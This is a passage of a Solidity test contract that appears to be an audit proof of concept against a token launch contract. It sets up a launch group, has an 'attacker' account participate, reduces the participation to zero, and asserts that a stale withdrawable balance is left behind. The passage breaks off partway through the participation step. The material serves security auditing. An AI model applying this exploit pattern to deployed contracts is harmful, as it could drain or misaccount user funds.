// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_524_L03_r1 is ExhibitHarness {
    bytes32 constant GROUP = bytes32("L03_GROUP");
    bytes32 constant P1 = bytes32("L03_P1");
    bytes32 constant P2 = bytes32("L03_P2");
    bytes32 constant UID = bytes32(uint256(2));

    function exploit() internal override {
        _attacker(user2);
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        _createGroup();
        _participate();
        _decreaseToZero();

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(withdrawable, 0, "stale withdrawable entry not present");
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 0,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP, address(currency), cfg, settings);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: P1,
            userId: UID,
            userAddress: user2,
            tokenAmount: 1000e18,
            currency: